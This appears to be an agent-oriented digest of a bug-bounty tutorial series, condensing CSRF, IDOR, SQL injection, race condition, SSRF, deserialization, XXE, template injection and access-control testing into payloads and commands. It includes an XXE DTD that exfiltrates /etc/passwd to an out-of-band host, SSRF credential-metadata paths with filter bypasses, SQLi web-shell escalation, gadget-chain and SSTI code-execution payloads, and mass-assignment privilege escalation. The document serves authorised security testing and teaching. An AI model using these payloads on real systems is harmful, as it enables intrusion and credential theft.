- How to find CSRF — list state-changing actions; inspect token; remove/blank/reuse/method-swap; SameSite decision tree.
- Building a PoC — GET `<img>`, POST auto-submit form; Burp Engagement tools → Generate CSRF PoC; prove in second test account.
- Bypassing weak defenses — weak defense → bypass table (8 rows).
- Escalating to ATO — email change w/o re-auth → password reset; force OAuth/social link; add admin/role change.
- Prevention — tokens (unpredictable, session-bound, validated), SameSite, Origin/Referer validation, re-auth.
- Tools — Burp CSRF PoC generator, Repeater, XSRFProbe, DevTools cookie flags, 2nd browser profile, Collaborator; workflow; decode/entropy-check tokens.
- Cheat sheet — POST form, GET img/top-level nav, JSON via `enctype="text/plain"`, Repeater bypass checklist.
- Good practice & pitfalls; hands-on; FAQ (what enables CSRF; read-only; does Lax kill CSRF; token safe?; escalation).
### Techniques, checks & commands
- Targets: email/password change, add-member, delete, purchase, settings toggles, OAuth linking — any state change authenticated only by cookies.
- PoCs: GET `<img src="https://target/transfer?to=attacker&amount=1000">` or top-level nav `<script>location="https://target/transfer?..."</script>` (survives `SameSite=Lax`); POST `<form action=".../account/email" method="POST"><input type="hidden" name="email" value="attacker@yourdomain.test"><input type="hidden" name="csrf" value=""></form><script>document.forms[0].submit();</script>`; JSON without preflight: `<form enctype="text/plain"><input name='{"email":"attacker@yourdomain.test","ignore":"' value='"}'>`.
- Repeater bypass checklist: remove token param entirely; send empty token; reuse account A's token in B's request (not session-bound); POST→GET (method-dependent validation); strip `Origin`/`Referer`; move token body↔header; empty/duplicate token values; custom-header-only token → try plain form submission; double-submit cookie → set cookie from a subdomain you control; content-type gating → `text/plain`/`application/x-www-form-urlencoded`.
- SameSite=Lax (browser default) still sends cookies on top-level GET navigations → hunt GET-able state changes, sibling subdomains, redirect gaps, apps that don't set SameSite.
- Token quality: paste into Burp Decoder / run XSRFProbe entropy analysis — static, time-based, or cross-user-shared tokens = no protection (confirm by cross-account reuse).
- Escalation: CSRF email change (no current-password) → normal forgot-password → reset link to attacker inbox = ATO; force-link attacker OAuth/social account; add attacker as admin / role change.
- Confirmation: host PoC, open in browser logged into own second test account, verify persisted state change.
- Report: settings-toggle CSRF is minor; chain to auth/privilege path for severity.
### Maps to
- methodology/cards/vuln/csrf-cross-site-request-forgery.md, methodology/cards/vuln/account-takeover.md, methodology/cards/vuln/oauth-to-account-takeover.md, methodology/cards/vuln/hacking-with-cookies.md; skills `csrf`, `ato`.

## Bug Bounty Bootcamp: Part 10 - Insecure Direct Object References (IDOR)
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-10-insecure-direct-object-references-idor/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-10-insecure-direct-object-references-idor.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — missing object-level authz (BOLA); tamper IDs; reads vs writes; UUIDs are obscurity; methods/versions/nested; enumerate; fix server-side.
- What is IDOR — authenticated but object ownership never checked.
- How to find IDOR — catalog refs (path/query/body/headers/cookies) with accounts A+B; swap; read vs write; two accounts mandatory.
- Unpredictable IDs — leaks in other responses/search/autocomplete/exports/emails/shared links; low-priv endpoints exposing IDs; predictable "random"; alternate attribute (username/email/slug).
- Where else IDOR hides — HTTP methods, API versions/parallel (mobile vs web) backends, nested/encoded params, blind/write-only, mass-assignment overlap.
- Escalating IDOR — enumerate sequential IDs, write > read, modify auth fields → takeover; quantify; enumerate responsibly.
- Prevention — per-access server-side authz, scoped queries `WHERE owner_id = :current_user`, UUID not a control, centralize checks.
- Tools — Autorize, Auth Analyzer, Repeater/Intruder, ffuf, arjun/x8, jq/grep; Autorize workflow.
- Cheat sheet — Repeater swap, ffuf seq sample, verb loop, v1 legacy, UUID harvest with jq, owner_id mass-assignment.
- Good practice & pitfalls; hands-on; FAQ.
### Techniques, checks & commands
- Swap: `GET /api/orders/2048` with `Cookie: session=<A>` (A asking B's object). Proof = A reading/modifying B's object; same-account ID change proves nothing.
- Bounded sample enumeration (floor: own/adjacent tiny range, no dump): `ffuf -u 'https://target.com/api/orders/FUZZ' -H 'Cookie: session=<A session>' -w <(seq 2040 2060) -mc 200 -o idor.json`.
- Verb sweep: `for m in GET POST PUT PATCH OPTIONS; do curl -s -X $m -H "Cookie: session=<A>" https://target.com/api/orders/2048 -o /dev/null -w "$m %{http_code}\n"; done` (floor: DELETE is never sent, even on your own B; record it as reachable-but-unfired from `OPTIONS`/`Allow` or the 405-vs-403 shape (Floor §1.4)).
- Legacy version: `curl -s -H "Cookie: session=<A>" https://target.com/api/v1/orders/2048` — v1/v2 and mobile vs web backends differ.
- UUID harvest: `curl -s -H "Cookie: session=<A>" https://target.com/api/search?q=a | jq -r '..|.id? // empty' | sort -u` — IDs leak in listings, search, exports, notifications, autocomplete, emails, shared links; low-priv endpoint IDs reused on high-priv ones.
- Hiding spots: nested JSON `{"account":{"id":7}}`, arrays, second params, base64-encoded IDs; blind write IDOR confirmed via side effects.
- Mass-assignment cousin: `POST /api/documents {"title":"x","owner_id":<victim-user-id>}`.
- Autorize pattern: replay each captured HAR request with the other controlled session; flag if still 200 with the same body (Floor §1.7: no intercepting proxy) — mark Bypassed / Enforced / Is enforced???; manually confirm "Bypassed!" hits. Auth Analyzer = multi-session alternative.
- Severity: read < write/delete; modifying email/password-reset fields/roles/payment = takeover; quantify data class + user count.
### Maps to
- methodology/cards/vuln/idor.md, methodology/cards/vuln/mass-assignment-cwe-915.md, methodology/cards/vuln/uuid-insecurities.md, methodology/cards/vuln/web-api-pentesting.md, methodology/cards/tool/burp-suite.md; skill `idor`.

## Bug Bounty Bootcamp: Part 11 - SQL Injection
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-11-sql-injection/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-11-sql-injection.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — concatenation; in-band/blind/OOB; confirm with break + true/false; impact to RCE; filter bypass; sqlmap responsibly; parameterize.
- What is SQLi — `' OR '1'='1`; inputs beyond login: search, filters, ORDER BY, pagination, headers, cookies, JSON.
- Exploitation techniques — error-based, UNION-based, boolean, time-based, OOB DNS/HTTP.
- Finding and confirming — break chars, true/false pair, context + DBMS, escalate per feedback; read-only only.
- Extracting data and escalating — schema via information_schema, targeted dump, auth bypass, file read/write, command exec.
- Bypassing filters and WAFs — obstacle → bypass table.
- Using sqlmap responsibly — scope/automation rules, throttle, enumerate over dump, no os-shell/file-write, verify manually.
- Prevention — parameterized queries, safe ORM, least privilege, allowlist ORDER BY.
- Tools — sqlmap, ghauri, Burp, Burp Scanner/nuclei, SQLiPy, Collaborator/interactsh, --tamper; workflow.
- Cheat sheet — manual payloads, sqlmap enumerate→targeted, blind+tamper, ghauri.
- Good practice & pitfalls; hands-on; FAQ.
### Techniques, checks & commands
- Break chars: `'`, `"`, `)`, `\`. True/false pair: `' AND '1'='1` vs `' AND '1'='2` → predictable divergence = confirmed.
- Auth bypass: `' OR 1=1-- -`. Time: `' AND SLEEP(5)-- -` (MySQL), `'; WAITFOR DELAY '0:0:5'-- -` (MSSQL). UNION: `' ORDER BY 5-- -` (column count) then `' UNION SELECT NULL,@@version,NULL-- -`.
- Escalation (privilege-dependent; floor: only if program permits RCE demo): `LOAD_FILE`, `OPENROWSET` file read; `INTO OUTFILE` web shell; `xp_cmdshell` (MSSQL); `COPY ... FROM PROGRAM` (Postgres).
- Filter/WAF bypass: `SeLeCt`, `SEL/**/ECT`; spaces → `/**/`, `%09`, `%0a`, parentheses; quotes → numeric context, `CHAR()`/hex strings; OR/AND → `||`/`&&`; `=` → `LIKE`/`IN`/`BETWEEN`; comment stripped → close quote and balance the query; WAF → URL/double-URL encode, inline comments, DBMS-specific syntax.
- sqlmap (saved request keeps session and tests headers/cookies/JSON): `sqlmap -r request.txt --batch --banner --current-user --current-db`; `--dbs`; `-D app -T users --columns`; `-D app -T users -C email --where "id=1" --dump` (single targeted row); `sqlmap -r request.txt --technique=BT --delay 1 --level 3 --risk 2 --tamper=space2comment,between,charencode`. Never `--os-shell`/`--file-write`/DROP/DELETE/UPDATE unless explicitly permitted.
- ghauri alternative (strong on blind): `ghauri -r request.txt --dbs --batch --confirm`. SQLiPy = Burp→sqlmap bridge.
- Report: vulnerable request + confirming payload pair + minimal data proof, not raw sqlmap logs.
- Fix notes: prepared statements; ORM raw-query escape hatches and `ORDER BY` column names (unparameterizable) need allowlists; least-privilege DB account.
### Maps to
- methodology/cards/vuln/sql-injection.md, methodology/cards/tool/sqlmap.md, methodology/cards/vuln/sql-login-bypass.md, methodology/cards/vuln/mysql-injection.md, methodology/cards/vuln/mssql-injection.md, methodology/cards/vuln/postgresql-injection.md, methodology/cards/vuln/orm-injection.md; skill `sqli`.

## Bug Bounty Bootcamp: Part 12 - Race Conditions
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-12-race-conditions/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-12-race-conditions.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — TOCTOU; once/limited targets; parallel single-packet; confirm by end state; impact; fixes.
- What is a race condition — coupon check-then-use interleave.
- Race-prone endpoints — financial, coupons/promos, quotas/limits, one-time tokens, state transitions.
- Exploiting — capture, send group in parallel (HTTP/2 single-packet), reduce jitter, measure end state; single-packet attack explained.
- Confirming and measuring — persistent result, not status codes; prove minimally.
- Real-world impact — double-spend, stacking, limit bypass, duplicate one-time rewards.
- Prevention — atomic conditional UPDATE, locking, idempotency keys, DB constraints (unique, CHECK balance >= 0).
- Tools — Repeater parallel group, Turbo Intruder (race-single-packet-attack.py), race-the-web, asyncio/aiohttp, Go; workflow.
- Cheat sheet — Turbo Intruder gate script, aiohttp racer, state-check curl, target verbs.
- Good practice & pitfalls (vary concurrency, multi-step races); hands-on; FAQ.
### Techniques, checks & commands
- Targets (rules enforced in app code, not data layer): `redeem`, `withdraw`, `transfer`, `vote`, `like`, `follow`, `invite`, `apply-coupon`, `activate-trial`, daily send caps, referral bonuses, one-time token consumption (invite/reset/verify links), approve/cancel, claim/assign, upgrade/downgrade.
- Turbo Intruder: `engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1, engine=Engine.BURP2)`; `for i in range(30): engine.queue(target.req, gate='race1')`; `engine.openGate('race1')`.
- Own-lab async racer: `asyncio.gather(*[hit(s) for _ in range(30)])` with `aiohttp.ClientSession` posting `{"code":"WELCOME50"}`.
- State-based confirmation: `curl -s -H "Cookie: session=<A>" https://target/api/wallet | jq '.balance, .coupons'` → negative balance / 2+ redemptions / limit exceeded. Several 200s ≠ success.
- Tuning: vary concurrency (some windows need 2, others dozens); single-packet / last-byte sync before concluding safe; multi-step TOCTOU across two endpoints (check in one, consume in another).
- Floor: prove break once/minimally on own accounts; describe scalable impact; no real financial drain.
### Maps to
- methodology/cards/vuln/race-condition.md, methodology/cards/vuln/business-logic-vulnerabilities.md, methodology/cards/vuln/rate-limit-bypass.md, methodology/cards/vuln/bypass-payment-process.md; skills `race-condition`, `business-logic`.

## Bucket summary (bbb-a)
- posts covered: 12/12 (all read in full).
- new-card candidates: (1) "report-writing / submission craft" — 8-part report, report states, conflict handling, dismissal reasons (lives in skills `bb-doctrine-reporting`/`report-writing`, no methodology card); (2) "program selection" — asset-type/scope/payout/response-time rubric and VDP/private-invite strategy (no card; fits scope/orient doctrine). Both are process docs rather than vuln cards.
- arsenal candidates: none (textbook material, no specific real-world bug or novel primitive).
- floor flags: XSS impact PoCs in part 6 exfiltrate cookies/localStorage tokens to a collector and auto-change email (reference-only — system proof limit is benign marker); part 11 SQLi escalation (`--os-shell`, `--file-write`, `INTO OUTFILE` web shell, `xp_cmdshell`, `COPY ... PROGRAM`) and destructive DROP/DELETE/UPDATE (reference-only); part 10 verb loop includes DELETE on another user's object and ffuf ID enumeration (bound to own accounts); part 12 races on financial endpoints (minimal proof only, no real value drain); part 8 clickjacking PoC frames `/account/delete` (use non-destructive action); part 9 CSRF GET transfer PoC (own accounts, no real money).

---

## Bug Bounty Bootcamp: Part 13 - Server-Side Request Forgery (SSRF)
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-13-server-side-request-forgery-ssrf/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-13-server-side-request-forgery-ssrf.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — server becomes attacker's proxy; network position is the power; metadata is the prize; blind still exploitable; filters bypassable; defenses.
- What is SSRF? — server-side fetch features (webhook callback, import-from-URL, link preview, URL→PDF/image, SSO metadata fetch, avatar-by-URL) with attacker-chosen destination.
- How do you find SSRF? — obvious URL params + indirect fetchers; point at an OOB host first; in-band vs blind branch.
- What do you target with SSRF? — loopback, RFC1918, cloud metadata, alternative schemes.
- How do you exploit blind SSRF? — OOB callback, timing oracle, side-effect leakage, gopher/redirect chaining.
- How do you bypass allowlists and IP filters? — encoding table, DNS rebinding, redirect TOCTOU, scheme swap, userinfo/path host-substring tricks.
- How is SSRF prevented? — resolved-IP allowlist re-checked after redirects, scheme/redirect restriction, IMDSv2, egress segmentation.
- Tools of the Trade — Collaborator/interactsh, SSRFmap, Gopherus, gf/qsreplace, nuclei ssrf templates, Repeater.
- Command & Payload Cheat Sheet — spray one-liner, target URLs, IP encodings, SSRFmap invocation.
- Good Practice / Pitfalls, Hands-On Practice, FAQ (why dangerous, metadata, blind, allowlist bypass, prevention), Related (Parts 7, 12, 15).
### Techniques, checks & commands
- Sinks (params): `url=`, `uri=`, `image_url=`, `callback=`, `webhook=`, `feed=`, `dest=`, `proxy=`. Indirect: file imports, PDF/screenshot generators, XML/SVG parsers (XXE→SSRF), SSO/OIDC discovery URLs, `Host`/`Referer`-driven fetches, link previews, avatar-by-URL.
- Step 1 always: point the fetch at Collaborator/interactsh. DNS or HTTP hit from target IP = SSRF confirmed (even with no body). Response body returned = in-band; callback only = blind.
- Targets after confirmation: `http://127.0.0.1:80/`, `http://localhost/admin` (services bound to loopback, debug/admin consoles); RFC1918 `10/8`, `172.16/12`, `192.168/16` (DBs, dashboards, queues, caches).
- Metadata: AWS IMDSv1 `http://169.254.169.254/latest/meta-data/iam/security-credentials/`; GCP `http://metadata.google.internal/computeMetadata/v1/` (needs `Metadata-Flavor: Google`); Azure `http://169.254.169.254/metadata/instance?api-version=2021-02-01`. Floor: prove reachability first — status / timing / response shape, or ONE metadata index path (e.g. `/latest/meta-data/`); then, unless the program's rules forbid it, read **ONE** credential document (AWS `iam/security-credentials/<role>`, GCP `service-accounts/default/token`, Azure `metadata/identity/oauth2/token`) — the IMDSv2 token PUT or the required metadata header (natively or via CRLF/gopher) is fine when needed to reach it; secret values redacted at capture — reported, never used, validated (no `sts get-caller-identity`) or reused; no metadata sweep or credential-path template sweep, no lateral movement, `/user-data` only if needed and redacted; using the credential is the described, unfired ceiling (SYSTEM-PROMPT §8/§13).
- Other schemes (library-dependent): `file:///etc/passwd`, `dict://127.0.0.1:6379/info`, `gopher://127.0.0.1:6379/_<redis-payload>` (build with Gopherus for Redis/MySQL/SMTP/FastCGI).
- Blind SSRF: OOB first; then timing differences to infer open internal host/port; watch side effects (generated PDF, cached preview may embed fetched content); gopher or redirect chaining can still deliver an action to an internal service.
- Bypass table:
  - loopback blocked → `localhost`, `0.0.0.0`, `0`, `127.1`, `[::1]`, `2130706433` (decimal), `0x7f000001` (hex), `017700000001` (octal), `127.0.0.1.nip.io`.
  - 169.254.169.254 blocked → same encodings; `[::ffff:169.254.169.254]` (IPv4-mapped IPv6).
  - hostname allowlist → DNS rebinding (TTL 0: first resolve allowed, then internal); own domain resolving to internal IP.
  - validate-then-fetch → allowed host that 302s to internal target (`http://allowed.target.com/redirect?to=http://169.254.169.254/`) when redirects are followed — chain an open redirect (Part 7).
  - only http/https blocked → try `file://`, `gopher://`, `dict://`.
  - host-substring check → `@` userinfo or allowed host embedded in path.
- Decision rule: the root weakness is validating hostname instead of resolved IP after redirects — test redirect-follow explicitly.
- Detection sweep one-liner: `cat urls.txt | gf ssrf | qsreplace 'http://PAYLOAD.oast.fun' | httpx -silent -mc 200,301,302,403,500` then watch interactsh.
- SSRFmap: `python3 ssrfmap.py -r request.txt -p url -m readfiles,portscan,aws` (lab only — `aws`/`portscan` are sweeps; on a target read ONE metadata credential document by hand, redacted, never used — SYSTEM-PROMPT §8).
- nuclei ssrf templates for templated metadata **reachability** checks (index/status only — exclude credential-path templates; no credential-path template sweep); fetch the one credential document by hand, redacted, if the program allows.
- Reporting: the proven rung is metadata reachability, or — when the one credential document was retrieved (redacted) — credential theft demonstrated (typically Critical); describe IAM creds→cloud access as the unfired ceiling (the credential is never used — SYSTEM-PROMPT §8/§13); metadata reach is the medium→critical difference.
- Defenses (for verify-fix): resolved-IP allowlist re-validated after each redirect; only http(s); no cross-host redirects; IMDSv2 + block 169.254.169.254 from workloads; egress firewall.
### Maps to
- methodology/cards/vuln/ssrf-server-side-request-forgery.md, methodology/cards/vuln/cloud-ssrf.md, methodology/cards/vuln/url-format-bypass.md, methodology/cards/vuln/open-redirect.md, methodology/cards/vuln/xxe-xee-xml-external-entity.md; skills `ssrf`, `open-redirect`, `cloud-misconfig`.

## Bug Bounty Bootcamp: Part 14 - Insecure Deserialization
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-14-insecure-deserialization/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-14-insecure-deserialization.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — native formats instantiate classes; gadget chains; signatures; impacts; tools; fix.
- What are serialization and deserialization? — native formats carry class + run magic/callbacks; JSON into plain maps is data-only.
- What is a gadget chain? — chaining existing library methods (e.g. Apache Commons Collections) from magic-method entry to sink.
- How do you recognize serialized data? — per-language signature table + generic opaque state blobs.
- How do you find and exploit it? — spot blob, confirm it is deserialized, identify format/framework, benign OOB payload, try other chains/object injection.
- What's the impact? — RCE, object injection, auth bypass, SSRF/file read via gadgets, DoS.
- How is insecure deserialization prevented? — avoid native deser, JSON + schema, type allowlist (look-ahead), HMAC, patching, least privilege.
- Tools of the Trade — ysoserial, ysoserial.net, phpggc, GadgetProbe, Java Deserialization Scanner, Freddy, marshalsec, interactsh.
- Command & Payload Cheat Sheet — signatures, payload generation per language, ViewState.
- Good Practice / Pitfalls, Hands-On Practice, FAQ, Related (Parts 13, 15, 18).
### Techniques, checks & commands
- Signatures: Java base64 `rO0AB` / raw `AC ED 00 05`; PHP `O:8:"ClassName":1:{...}` objects and `a:2:{...}` arrays; Python pickle starts `\x80` (often base64); .NET BinaryFormatter/ObjectStateFormatter base64 `AAEAAAD` (ViewState); Ruby Marshal `\x04\x08`.
- Where: cookies, hidden form fields, `Authorization`/custom headers, API bodies, cache entries, message-queue payloads; any opaque `token`/`state` blob that round-trips object state.
- Confirm deserialization: tamper the blob — a format-specific error/behavior change shows it is being parsed.
- Dangerous sinks: Java `readObject`, PHP `unserialize`, Python `pickle.loads`, Ruby `Marshal.load`, .NET `BinaryFormatter`.
- Java: GadgetProbe (Burp) first to learn which gadget libraries are on the classpath, then pick the matching chain: `java -jar ysoserial.jar CommonsCollections5 'nslookup x.oast.fun' | base64 -w0`.
- PHP: `phpggc Laravel/RCE1 system 'nslookup x.oast.fun' -b` (choose the chain for the detected framework: Laravel, Symfony, WordPress...).
- .NET: `ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "nslookup x.oast.fun"`; ViewState when MAC off or machine key leaked: `ysoserial.exe -p ViewState -g TextFormattingRunProperties --generator=<__VIEWSTATEGENERATOR> --validationkey=<KEY> --validationalg=SHA1 -c "nslookup x.oast.fun"`.
- Proof: benign OOB DNS/HTTP callback only, then stop. No callback → try other chains, or object injection (set trusted fields in the graph → privilege/auth bypass/logic change without RCE).
- Detection helpers: Java Deserialization Scanner (Burp), Freddy (Burp, Java/.NET), marshalsec (JNDI tooling).
- Report: blob location, format, chain used, observed OOB proof.
### Maps to
- methodology/cards/vuln/deserialization.md, methodology/cards/vuln/java-dns-deserialization-and-gadgetprobe.md, methodology/cards/vuln/exploiting-__viewstate-parameter.md, methodology/cards/vuln/exploiting-__viewstate-knowing-the-secret.md, methodology/cards/vuln/basic-java-deserialization-objectinputstream-readobject.md, methodology/cards/vuln/python-yaml-deserialization.md; skills `deserialization`, `rce`.

## Bug Bounty Bootcamp: Part 15 - XML External Entity (XXE)
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-15-xml-external-entity-xxe/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-15-xml-external-entity-xxe.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — DTD + external entities; in-band vs blind; impacts (file read, SSRF, DoS, expect:// RCE); surfaces; OOB; fix.
- What are XML entities and DTDs? — internal vs external (SYSTEM) entity.
- In-band vs blind (out-of-band) XXE — reflection, external-DTD exfil, error-based.
- Where does XXE hide? — SOAP/XML APIs, REST via Content-Type switch, uploads (SVG, DOCX/XLSX/PPTX), SAML, RSS/Atom/sitemaps, server-side SVG/PDF rendering.
- How do you find and exploit XXE? — internal entity → external to Collaborator → in-band read → OOB DTD → SSRF pivot.
- How do you escalate XXE? — secrets/config/keys, SSRF/metadata, billion laughs (never prod), PHP expect://.
- How is XXE prevented? — disable DTD/external entities, secure processing, JSON, least privilege.
- Tools of the Trade — Burp Repeater/Scanner, interactsh, XXEinjector, oxml_xxe, docem, PayloadsAllTheThings.
- Command & Payload Cheat Sheet; Good Practice; Hands-On; FAQ; Related (Parts 13, 14, 16).
### Techniques, checks & commands
- Order of tests: (1) internal entity `<!DOCTYPE foo [ <!ENTITY name "Vickie"> ]><user>&name;</user>` — does expansion happen? (2) external entity at OOB `<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://PAYLOAD.oast.fun/x"> ]><root><data>&xxe;</data></root>` (3) in-band read `file:///etc/passwd` (prefer `/etc/hostname` as benign proof) (4) OOB DTD (5) SSRF pivot to internal/metadata.
- In-band: `<?xml version="1.0"?><!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><root><data>&xxe;</data></root>`.
- SSRF via entity: `SYSTEM "http://169.254.169.254/latest/meta-data/"` (index — reachability; then, unless the program's rules forbid it, ONE credential document, redacted at capture, never used; using it is the described, unfired ceiling).
- Blind OOB exfil — hosted `evil.dtd`: `<!ENTITY % file SYSTEM "file:///etc/passwd">` `<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://PAYLOAD.oast.fun/?d=%file;'>">` `%eval;` `%exfil;` — request body: `<!DOCTYPE foo [ <!ENTITY % ext SYSTEM "http://your.server/evil.dtd"> %ext; ]><root>x</root>`.
- Error-based: force a parser error whose message contains the target file content.
- No callback → try CDATA / parameter-entity tricks and other surfaces.
- Surface expansion: switch `Content-Type: application/json` → `application/xml` and send an XML body to JSON APIs; uploads SVG avatars, DOCX/XLSX/PPTX (zipped XML), XML config imports; SAML assertions; RSS/Atom feeds; XML sitemaps; server-side SVG rasterize / PDF generation.
- Tools: `python XXEinjector.py --host=your.server --path=/etc/passwd --file=request.txt --oob=http`; `python oxml_xxe/tool.py` (inject XXE into docx/xlsx/svg then upload); docem (embed XXE/XSS into Office docs at scale); Burp Scanner auto-detects many.
- Escalation: app source, config, `.env`, private/SSH keys → chain secrets; metadata creds; PHP `expect://` RCE if wrapper enabled. Billion laughs: note only, never fire (floor).
- Fix markers for verify-fix: `disallow-doctype-decl`, disable `external-general-entities` and `external-parameter-entities`, FEATURE_SECURE_PROCESSING.
### Maps to
- methodology/cards/vuln/xxe-xee-xml-external-entity.md, methodology/cards/vuln/ssrf-server-side-request-forgery.md, methodology/cards/vuln/file-upload.md, methodology/cards/vuln/saml-attacks.md; skills `xxe`, `ssrf`, `file-upload`, `saml`.

## Bug Bounty Bootcamp: Part 16 - Template Injection
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-16-template-injection/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-16-template-injection.md
relevance: web-bb-core
NOTE (source defect): the local markdown lost every `{{...}}` expression (static-site Liquid rendering ate them) — the Jinja2/Twig payload lines and the `{{7*7}}` / `{{7*'7'}}` probes are blank in the file. The Jinja2/Twig items below are restored from standard SSTI knowledge, flagged [restored].
### Topics (complete)
- Key Takeaways — input concatenated into template vs passed as data; SSTI vs XSS; polyglot probes; engine fingerprint; object-hierarchy walk; sandboxes; fix.
- What is SSTI, and how is it different from XSS? — `render("Hello " + name)` vs `render(tpl, name=name)`; comparison table (where code runs, impact, probe, fix).
- How do you detect SSTI and identify the engine? — polyglot, `7*'7'` string-repetition fingerprint, error messages/headers/recon.
- How do you escalate SSTI to RCE? — per-engine table (Jinja2, Twig, Freemarker, Velocity, Smarty, ERB); sandbox escape.
- How is template injection prevented? — data not template, logic-less/sandboxed engines, patching, isolate user-template features.
- Tools of the Trade — tplmap, SSTImap, Burp Repeater, interactsh, PayloadsAllTheThings SSTI, J2EEScan / backslash-powered scanning.
- Command & Payload Cheat Sheet; Good Practice; Hands-On; FAQ (SSTI vs XSS, blind engine detection, why RCE, sandbox, fix); Related (Parts 6, 15, 18).
### Techniques, checks & commands
- Detection polyglot (one string, many syntaxes): `${7*7}  <%= 7*7 %>  #{7*7}  {7*7}  *{7*7}` plus `{{7*7}}` [restored]; compact form from post: `${7*7}$#{7*7}%{7*7}[[${7*7}]]` (with a `{{7*7}}` prefix [restored]). Signal: `49` rendered server-side = SSTI; literal reflection or browser execution = XSS path instead.
- Fingerprint: `{{7*'7'}}` [restored] → `7777777` = Jinja2/Twig-family string repetition; `49` = others. Also read error messages, framework headers, Part-5 tech fingerprint. Fingerprint before escalating — wrong-engine payloads look like "not vulnerable".
- Escalation concepts per engine:
  - Jinja2 (Python): walk `__class__` → `__mro__` → `__subclasses__()` to reach `os`/`subprocess` [payload line restored conceptually: `{{''.__class__.__mro__[1].__subclasses__()}}` then locate a Popen/os gadget].
  - Twig (PHP): registered filters/functions mapped to `system` (e.g. `{{['id']|filter('system')}}` [restored]).
  - Freemarker (Java): `<#assign x="freemarker.template.utility.Execute"?new()>${ x("id") }`.
  - Velocity (Java): `#set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("exec",...)`.
  - ERB (Ruby): `<%= `id` %>`, `<%= system('id') %>`.
  - Smarty (PHP): `{system('id')}`, `{php}system('id');{/php}` (version-dependent).
- Sandboxed engines: escalation becomes a sandbox escape — hunt an object the sandbox forgot to restrict; sandbox present may cap impact at data disclosure but historically often bypassable.
- Automation: `python3 sstimap.py -u 'https://target/page?name=*' --os-cmd 'nslookup x.oast.fun'`; `tplmap -u 'https://target/page?name=*'` — then reproduce the key payload by hand for the report.
- Proof: benign `nslookup`/`curl` OOB to interactsh (replace `id` with OOB per floor); stop at callback.
- Where to look first: user-templating features — email/notification templates, custom report builders, "personalization" fields.
- Report: engine, probe, chain, proof.
### Maps to
- methodology/cards/vuln/ssti-server-side-template-injection.md, methodology/cards/vuln/jinja2-ssti.md, methodology/cards/vuln/el-expression-language.md, methodology/cards/vuln/client-side-template-injection-csti.md; skills `ssti`, `rce`.

## Bug Bounty Bootcamp: Part 17 - Application Logic Errors and Broken Access Control
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-17-application-logic-errors-and-broken-access-control/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-17-application-logic-errors-and-broken-access-control.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — logic errors vs broken access control; scanner-blind; horizontal vs vertical; techniques; map-then-violate; impact; fixes.
- Why do scanners miss these bugs? — no payload signature; rule lives in the business.
- How do you map intended behavior? — roles/permissions matrix, workflow state machines, money/value flows, trust boundaries (client vs server).
- What are the common logic-error techniques? — price tampering, quantity abuse, coupon stacking, step-skipping, replay/re-use, client-side-check trust, mass assignment.
- Horizontal vs vertical access control — IDOR/cross-tenant vs admin/user-mgmt/config/impersonation.
- How do you hunt broken access control? — forced browsing, role/flag params, verb/API-version gaps, Referer/UI-only gating, tenant id swap.
- How do you escalate impact? — free goods, cross-user/tenant data, admin functions → create admins/impersonate/config.
- How are these bugs prevented? — central deny-by-default authz, server-side state enforcement, server-recomputed values, explicit field allowlists.
- Tools of the Trade — Autorize/Auth Analyzer, Repeater/Proxy, Param Miner, ffuf/dirsearch, Autoswagger/swagger parsing, arjun/x8, roles matrix.
- Command & Payload Cheat Sheet; Good Practice; Hands-On; FAQ (scanner blind, horiz vs vert, mass assignment, unlinked admin page, severity); Related (Parts 10, 12, 16).
### Techniques, checks & commands
- Mapping step (before any test): build (a) roles×actions matrix: anonymous, user, premium, staff, admin; (b) workflow state machine for checkout/KYC/onboarding/approvals with the guard on each step; (c) value flows: price, discount, balance, quantity, currency, refund; (d) list of client-supplied values the server trusts. For each assumption ask "what if I skip/change/do it as a lower role?"
- Prioritize where value changes hands + where the server trusts client values (price, balance, role, verification flags).
- Price/quantity/currency tamper (controlled account, test SKU): `POST /api/checkout {"item":"PRO-PLAN","price":1,"quantity":-1,"currency":"XXX","discount":100}` — negative or fractional quantity can invert totals; bogus currency code.
- Coupon/discount stacking: apply single-use or mutually exclusive discounts more than once.
- Step-skipping: call the final endpoint directly, e.g. `POST /api/order/confirm {"order_id":"<created-but-unpaid>"}`; signal = order confirmed without payment/validation step.
- Replay / re-use: resend one-time tokens, receipts, confirmations.
- Client-trusted flags: server accepts UI-"validated" values like `is_verified=true`.
- Mass assignment: `PATCH /api/users/me {"name":"x","role":"admin","is_admin":true,"email_verified":true,"balance":999999,"owner_id":42}`; find candidate fields with Param Miner, arjun, x8; test every create/update endpoint.
